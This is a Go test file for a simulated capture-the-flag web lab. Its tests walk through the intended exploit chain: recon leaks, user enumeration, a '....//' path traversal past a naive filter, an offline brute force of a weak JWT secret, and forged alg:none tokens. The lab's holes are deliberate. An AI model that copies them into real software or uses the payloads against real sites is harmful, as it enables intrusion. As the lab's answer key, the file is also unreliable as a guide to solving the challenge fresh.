package restore

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"
)

type job struct {
	t   *testing.T
	url string
	c   *http.Client
}

func newJob(t *testing.T) *job {
	t.Helper()
	h, err := Handler(false)
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(h)
	t.Cleanup(srv.Close)
	jar, _ := cookiejar.New(nil)
	return &job{t: t, url: srv.URL, c: &http.Client{Jar: jar, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}}
}

func (j *job) req(method, path string, body string, head map[string]string) (*http.Response, string) {
	j.t.Helper()
	var r io.Reader
	if body != "" {
		r = strings.NewReader(body)
	}
	req, err := http.NewRequest(method, j.url+path, r)
	if err != nil {
		j.t.Fatal(err)
	}
	if body != "" {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	for k, v := range head {
		req.Header.Set(k, v)
	}
	res, err := j.c.Do(req)
	if err != nil {
		j.t.Fatal(err)
	}
	data, err := io.ReadAll(res.Body)
	res.Body.Close()
	if err != nil {
		j.t.Fatal(err)
	}
	return res, string(data)
}

func (j *job) get(path string) (int, string) {
	j.t.Helper()
	res, body := j.req("GET", path, "", nil)
	return res.StatusCode, body
}

func (j *job) want(path string, code int) string {
	j.t.Helper()
	got, body := j.get(path)
	if got != code {
		j.t.Fatalf("%s: got %d, want %d", path, got, code)
	}
	return body
}

func (j *job) login(user, pass string) int {
	j.t.Helper()
	res, _ := j.req("POST", "/wp-login.php", "log="+url.QueryEscape(user)+"&pwd="+url.QueryEscape(pass), nil)
	return res.StatusCode
}

func (j *job) state() view {
	j.t.Helper()
	body := j.want("/api/state", 200)
	var v view
	if err := json.Unmarshal([]byte(body), &v); err != nil {
		j.t.Fatal(err)
	}
	return v
}

func (j *job) flag(i int) string {
	j.t.Helper()
	s := j.state()
	if len(s.Flags) <= i {
		j.t.Fatalf("flag %d missing: %v", i, s.Flags)
	}
	return s.Flags[i]
}

func (j *job) reach(stage int) {
	j.t.Helper()
	if stage > 0 {
		j.want("/corner-admin-2023/", 200)
	}
	if stage > 1 {
		if code := j.login(adminUser, adminPass); code != http.StatusSeeOther {
			j.t.Fatalf("login: %d", code)
		}
	}
	if stage > 2 {
		j.want("/wp-content/plugins/corner-backup/download.php?file=....//....//backups/corner.env", 200)
	}
}

func hs(claims map[string]any) string {
	enc := func(v any) string {
		b, _ := json.Marshal(v)
		return base64.RawURLEncoding.EncodeToString(b)
	}
	head := enc(map[string]string{"alg": "HS256", "typ": "JWT"})
	body := enc(claims)
	mac := hmac.New(sha256.New, []byte(apiSecret))
	mac.Write([]byte(head + "." + body))
	return head + "." + body + "." + base64.RawURLEncoding.EncodeToString(mac.Sum(nil))
}

func none(claims map[string]any) string {
	enc := func(v any) string {
		b, _ := json.Marshal(v)
		return base64.RawURLEncoding.EncodeToString(b)
	}
	return enc(map[string]string{"alg": "none"}) + "." + enc(claims) + "."
}

func auth(token string) map[string]string {
	return map[string]string{"Authorization": "Bearer " + token}
}

func TestReconAndLogin(t *testing.T) {
	j := newJob(t)
	if s := j.state(); s.Stage != 0 || len(s.Flags) != 0 || !s.Site.Defaced {
		t.Fatal("fresh world is not defaced")
	}
	robots := j.want("/robots.txt", 200)
	if !strings.Contains(robots, "Disallow: /corner-admin/") || !strings.Contains(robots, "/wp-admin/") {
		t.Fatal("robots missing the bait")
	}
	// The stale path is a dead end, and the old login entry is off too.
	if code, _ := j.get("/corner-admin/"); code != 404 {
		t.Fatal("stale path should 404")
	}
	if code, _ := j.get("/wp-login.php"); code != 404 {
		t.Fatal("old login entry should 404 before recon")
	}
	if code := j.login(adminUser, adminPass); code != 404 {
		t.Fatalf("POST /wp-login.php should 404 before recon, got %d", code)
	}
	if j.state().Stage != 0 {
		t.Fatal("stale path advanced the stage")
	}
	home := j.want("/", 200)
	if !strings.Contains(home, "/corner-admin-2023/") || !strings.Contains(home, "X-Backup") {
		t.Fatal("homepage is missing the comment leak")
	}
	// The login hints must be readable before any restore, without leaking the API secret.
	for _, p := range []string{"/post/password-habit/", "/post/about/", "/post/deploy-hook/"} {
		body := j.want(p, 200)
		if body == "" {
			t.Fatalf("%s empty", p)
		}
		if strings.Contains(body, apiSecret) || strings.Contains(body, "/api/internal/restore") {
			t.Fatalf("%s leaked stage 4 secret or endpoint", p)
		}
	}
	users := j.want("/wp-json/wp/v2/users", 200)
	if !strings.Contains(users, `"slug":"`+adminUser+`"`) || !strings.Contains(users, hiddenPath) {
		t.Fatal("user enumeration does not expose the account")
	}
	if res, _ := j.req("GET", "/corner-admin-2023/", "", nil); res.StatusCode != 200 || res.Header.Get("X-Corner-Stage") != "1" {
		t.Fatal("hidden entry did not report the stage")
	}
	if code, _ := j.get("/corner-admin/"); code != 404 {
		t.Fatal("stale path should stay 404 even after recon")
	}
	if !strings.Contains(j.flag(0), "l3ft_th3_k3y_und3r_th3_m4t") {
		t.Fatal("wrong first flag")
	}
	// A dead end gives 401 (unknown user) versus a hint that the account exists.
	res, page := j.req("POST", "/wp-login.php", "log=admin&pwd=corner0815", nil)
	if res.StatusCode != http.StatusUnauthorized || !strings.Contains(page, "找不到這個使用者") {
		t.Fatal("unknown user not distinguished")
	}
	res, page = j.req("POST", "/wp-login.php", "log="+adminUser+"&pwd=nope", nil)
	if res.StatusCode != http.StatusUnauthorized || !strings.Contains(page, "密碼不正確") {
		t.Fatal("wrong password not distinguished")
	}
	if code := j.login(adminUser, "corner0815"); code != http.StatusSeeOther {
		t.Fatal("correct login rejected")
	}
	admin := j.want("/wp-admin/", 200)
	if !strings.Contains(admin, flagLogin) || !strings.Contains(admin, "eyJ") {
		t.Fatal("dashboard missing flag or viewer token")
	}
	if !strings.Contains(j.want("/wp-admin/api", 200), "viewer") {
		t.Fatal("api page missing role explanation")
	}
	postsPage := j.want("/wp-admin/posts", 200)
	if !strings.Contains(postsPage, "密碼不要用生日") || !strings.Contains(postsPage, "0404") {
		t.Fatal("admin posts missing unpublished drafts or phone passcode clue")
	}
}

func TestTraversal(t *testing.T) {
	j := newJob(t)
	j.reach(2)
	if code, _ := j.get("/wp-content/plugins/corner-backup/download.php?file=2023/08/README.txt"); code != 200 {
		t.Fatal("legit nested path broken")
	}
	// A naive filter leaves "backups/..." after the replacement.
	if code, _ := j.get("/wp-content/plugins/corner-backup/download.php?file=../../backups/corner.env"); code != 404 {
		t.Fatal("single ../ should not resolve")
	}
	res, body := j.req("GET", "/wp-content/plugins/corner-backup/download.php?file=....//....//backups/corner.env", "", nil)
	if res.StatusCode != 200 || res.Header.Get("X-Resolved-Path") != "" {
		t.Fatalf("traversal failed: %d", res.StatusCode)
	}
	if !strings.Contains(body, flagTraversal) || !strings.Contains(body, "corner-deploy-") || !strings.Contains(body, "0000-ffff") {
		t.Fatal("leak file missing flag or secret rule")
	}
	if strings.Contains(body, apiSecret) {
		t.Fatal("corner.env should describe the secret rule instead of printing it in plaintext")
	}
	if j.state().Stage != 3 {
		t.Fatal("stage 3 not recorded")
	}
	if !strings.Contains(j.want("/wp-admin/api", 200), flagTraversal) {
		t.Fatal("api page missing the flag after stage 3")
	}
	// The denied /backups route must still be denied.
	if code, _ := j.get("/backups/"); code != 404 {
		t.Fatal("/backups/ should not be served")
	}
	// The plugin source explains the filter.
	src := j.want("/wp-content/plugins/corner-backup/download.phps", 200)
	if !strings.Contains(src, "str_replace") {
		t.Fatal("plugin source missing the vulnerability")
	}
}

func TestInternalAPI(t *testing.T) {
	j := newJob(t)
	j.reach(3)
	if code := j.state().Stage; code != 3 {
		t.Fatal("setup")
	}
	if res, _ := j.req("GET", "/api/internal/status", "", nil); res.StatusCode != http.StatusUnauthorized {
		t.Fatal("status without token")
	}
	admin := j.want("/wp-admin/", 200)
	start := strings.Index(admin, "eyJ")
	if start < 0 {
		t.Fatal("no viewer token")
	}
	token := admin[start:]
	if end := strings.IndexAny(token, "<\" \n"); end >= 0 {
		token = token[:end]
	}
	if res, body := j.req("GET", "/api/internal/status", "", auth(token)); res.StatusCode != 200 || !strings.Contains(body, `"role":"viewer"`) {
		t.Fatal("viewer cannot read status")
	}
	if res, _ := j.req("POST", "/api/internal/restore", `{"snapshot":"2023-11-12"}`, auth(token)); res.StatusCode != http.StatusForbidden {
		t.Fatal("viewer applied a snapshot")
	}
	if res, _ := j.req("POST", "/api/internal/restore", `{}`, auth(hs(map[string]any{"role": "viewer"}))); res.StatusCode != http.StatusForbidden {
		t.Fatal("viewer-signed token accepted")
	}
	bad := hs(map[string]any{"role": "deployer"}) + "x"
	if res, body := j.req("POST", "/api/internal/restore", `{}`, auth(bad)); res.StatusCode != http.StatusUnauthorized || !strings.Contains(body, "簽章驗證失敗") {
		t.Fatalf("tampered signature not clearly reported: %d %s", res.StatusCode, body)
	}
	if res, body := j.req("POST", "/api/internal/restore", `{}`, auth(hs(map[string]any{"role": "deployer", "exp": time.Now().Add(-time.Hour).Unix()}))); res.StatusCode != http.StatusUnauthorized || !strings.Contains(body, "過期") {
		t.Fatalf("expired token not clearly reported: %d %s", res.StatusCode, body)
	}
	if res, body := j.req("POST", "/api/internal/restore", `{}`, auth("not-a-jwt")); res.StatusCode != http.StatusUnauthorized || !strings.Contains(body, "格式") {
		t.Fatalf("malformed token not clearly reported: %d %s", res.StatusCode, body)
	}
	// Crack the HS256 secret offline from the viewer token using the documented 4-hex rule.
	parts := strings.Split(token, ".")
	wantSig, err := base64.RawURLEncoding.DecodeString(parts[2])
	if err != nil {
		t.Fatal(err)
	}
	cracked := ""
	for n := 0; n < 0x10000; n++ {
		cand := fmt.Sprintf("corner-deploy-%04x", n)
		mac := hmac.New(sha256.New, []byte(cand))
		mac.Write([]byte(parts[0] + "." + parts[1]))
		if hmac.Equal(mac.Sum(nil), wantSig) {
			cracked = cand
			break
		}
	}
	if cracked != apiSecret {
		t.Fatalf("offline crack got %q, want %q", cracked, apiSecret)
	}
	// Padded Base64URL segments should also be accepted so students are not tripped by trailing '='.
	padEnc := func(v any) string {
		b, _ := json.Marshal(v)
		return base64.URLEncoding.EncodeToString(b)
	}
	paddedNone := padEnc(map[string]string{"alg": "none"}) + "." + padEnc(map[string]any{"role": "deployer"}) + "."
	if res, body := j.req("POST", "/api/internal/restore", `{"snapshot":"2023-11-12"}`, auth(paddedNone)); res.StatusCode != 200 || !strings.Contains(body, flagRestore) {
		t.Fatalf("padded alg:none rejected: %d %s", res.StatusCode, body)
	}
	s := j.state()
	if s.Stage != 4 || !s.Restored || s.Receipt == nil || s.Receipt.Flag != flagRestore {
		t.Fatal("restore not recorded")
	}
	if s.Site.Defaced || len(s.Site.Posts) < 9 {
		t.Fatal("site not restored")
	}
	if res, _ := j.req("POST", "/api/internal/restore", `{}`, auth(strings.TrimSuffix(none(map[string]any{"role": "deployer"}), "."))); res.StatusCode != 200 {
		t.Fatal("two-part none token rejected")
	}
}

func TestHSSecrets(t *testing.T) {
	j := newJob(t)
	j.reach(3)
	if res, _ := j.req("POST", "/api/internal/restore", `{}`, auth(hs(map[string]any{"role": "deployer"}))); res.StatusCode != 200 {
		t.Fatal("secret from the backup rejected")
	}
	if res, _ := j.req("POST", "/api/internal/restore", `{"snapshot":"1126"}`, auth(hs(map[string]any{"role": "deployer"}))); res.StatusCode != http.StatusUnprocessableEntity {
		t.Fatal("bad snapshot accepted")
	}
}

func TestRestoredSite(t *testing.T) {
	j := newJob(t)
	j.reach(3)
	j.req("POST", "/api/internal/restore", `{}`, auth(hs(map[string]any{"role": "deployer"})))
	home := j.want("/", 200)
	if strings.Contains(home, "X-Backup") || !strings.Contains(home, "角落") {
		t.Fatal("restored home still defaced")
	}
	if res, _ := j.req("GET", "/", "", nil); res.Header.Get("X-Backup-Plugin") != "" {
		t.Fatal("header leak survived the restore")
	}
	// The mobile hero flips to the newer crop with both drinks.
	j.want("/wp-content/uploads/2023/08/corner-640.jpg", 200)
	receipt := j.want("/api/receipt", 200)
	if !strings.Contains(receipt, flagRestore) {
		t.Fatal("receipt missing flag")
	}
	if code, _ := j.get("/post/about/"); code != 200 {
		t.Fatal("restored posts not servable")
	}
}

func TestStaticAndShell(t *testing.T) {
	j := newJob(t)
	for _, p := range []string{"/desk/", "/browser", "/wp-admin/admin.js", "/scene.js", "/main.js", "/style.css", "/site/site.css", "/site/browse.js", "/wp-admin/admin.css", "/assets/corner.svg", "/archive.json", "/photos/" + original} {
		if code, _ := j.get(p); code != 200 {
			t.Fatalf("%s: %d", p, code)
		}
	}
	if code, _ := j.get("/wp-admin/"); code != http.StatusNotFound {
		t.Fatal("anonymous admin not blocked")
	}
	type shellReply struct{ Out, Error, Cwd string }
	sh := func(cmd, cwd string) shellReply {
		body, _ := json.Marshal(map[string]string{"cmd": cmd, "cwd": cwd})
		res, out := j.req("POST", "/api/shell", string(body), map[string]string{"Content-Type": "application/json"})
		if res.StatusCode != 200 {
			t.Fatal("shell failed")
		}
		var r shellReply
		json.Unmarshal([]byte(out), &r)
		return r
	}
	if r := sh("cat notes.md", ""); !strings.Contains(r.Out, "備份") {
		t.Fatal("cat failed")
	}
	if r := sh("pwd", "/var/www/corner"); r.Out != "/var/www/corner" {
		t.Fatal("cwd not honoured")
	}
	if r := sh("ls", "/etc/nginx"); !strings.Contains(r.Out, "sites-enabled") {
		t.Fatal("ls failed")
	}
	if r := sh("cat nope", ""); r.Error == "" {
		t.Fatal("missing file not reported")
	}
	if r := sh("cd ../../../../..", "/"); r.Cwd != "/" {
		t.Fatal("jail escaped")
	}
	if r := sh("ls", "/"); !strings.Contains(r.Out, "var/") || r.Cwd != "/" {
		t.Fatalf("root ls reset cwd: out=%q cwd=%q", r.Out, r.Cwd)
	}
	if r := sh("ls -a", "/home/owen"); !strings.Contains(r.Out, ".ssh") {
		t.Fatal("ls -a did not list dotfiles")
	}
	if r := sh("ls -l", "/var/www/corner/backups"); !strings.Contains(r.Out, "root www-data") {
		t.Fatal("ls -l missing the private owner")
	}
	if r := sh("cat /var/www/corner/backups/corner.env", "/"); !strings.Contains(r.Error, "Permission denied") {
		t.Fatal("private backup readable from the shell")
	}
	if r := sh("head -n 2 /var/www/corner/backups/corner.env", "/"); !strings.Contains(r.Error, "Permission denied") || r.Out != "" {
		t.Fatal("head bypassed private file permissions")
	}
	if r := sh("grep deployer /var/www/corner/backups/corner.env", ""); !strings.Contains(r.Error, "Permission denied") || r.Out != "" {
		t.Fatal("grep bypassed private file permissions")
	}
	if r := sh("sha256sum /var/www/corner/backups/corner.env", "/"); !strings.Contains(r.Error, "Permission denied") || r.Out != "" {
		t.Fatal("sha256sum bypassed private file permissions")
	}
	if r := sh("cat /var/www/corner/backups/restore.log", "/"); r.Error == "" {
		t.Fatal("private restore log readable")
	}
	if r := sh("cat /var/www/corner/wp-content/plugins/corner-backup/download.php", "/"); r.Error != "" {
		t.Fatal("readable plugin source denied")
	}
	if r := sh("grep str_replace /var/www/corner/wp-content/plugins/corner-backup/download.php", ""); !strings.Contains(r.Out, "str_replace") || r.Error != "" {
		t.Fatal("grep failed on readable file")
	}
	if r := sh(`base64 -u '{"alg":"HS256","typ":"JWT"}'`, ""); r.Error != "" || r.Out != "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" {
		t.Fatalf("base64 -u failed: %+v", r)
	}
	if r := sh("base64 -d eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9", ""); r.Error != "" || r.Out != `{"alg":"HS256","typ":"JWT"}` {
		t.Fatalf("base64 -d failed: %+v", r)
	}
	tok := signToken(claims{Sub: adminUser, Role: "viewer", Exp: 1900000000})
	if r := sh("hmac "+apiSecret+" "+tok, ""); r.Error != "" || !strings.Contains(r.Out, "verify: OK") {
		t.Fatalf("hmac verify valid token failed: %+v", r)
	}
	if r := sh("hmac wrong-secret "+tok, ""); r.Error != "" || !strings.Contains(r.Out, "verify: MISMATCH") {
		t.Fatalf("hmac verify wrong secret failed: %+v", r)
	}
	parts := strings.Split(tok, ".")
	if r := sh("openssl dgst -sha256 -hmac "+apiSecret+" "+parts[0]+"."+parts[1], ""); r.Error != "" || !strings.Contains(r.Out, "b64url: "+parts[2]) {
		t.Fatalf("openssl dgst failed: %+v", r)
	}
	res, out := j.req("POST", "/api/try", `{"method":"GET","path":"/robots.txt"}`, map[string]string{"Content-Type": "application/json"})
	if res.StatusCode != 200 || !strings.Contains(out, "Disallow") {
		t.Fatal("request tool failed")
	}
}

func TestReset(t *testing.T) {
	j := newJob(t)
	j.reach(3)
	if res, _ := j.req("POST", "/api/reset", "", nil); res.StatusCode != 200 {
		t.Fatal("reset failed")
	}
	s := j.state()
	if s.Stage != 0 || s.LoggedIn || len(s.Flags) != 0 || !s.Site.Defaced {
		t.Fatal("reset kept progress")
	}
	if code, _ := j.get("/wp-admin/"); code != http.StatusNotFound {
		t.Fatal("session survived reset")
	}
}

func TestTokenFormat(t *testing.T) {
	j := newJob(t)
	j.reach(1)
	token := viewerToken()
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		t.Fatal("not a compact JWT")
	}
	raw, _ := base64.RawURLEncoding.DecodeString(parts[1])
	if !strings.Contains(string(raw), `"role":"viewer"`) {
		t.Fatal("claims unreadable")
	}
}
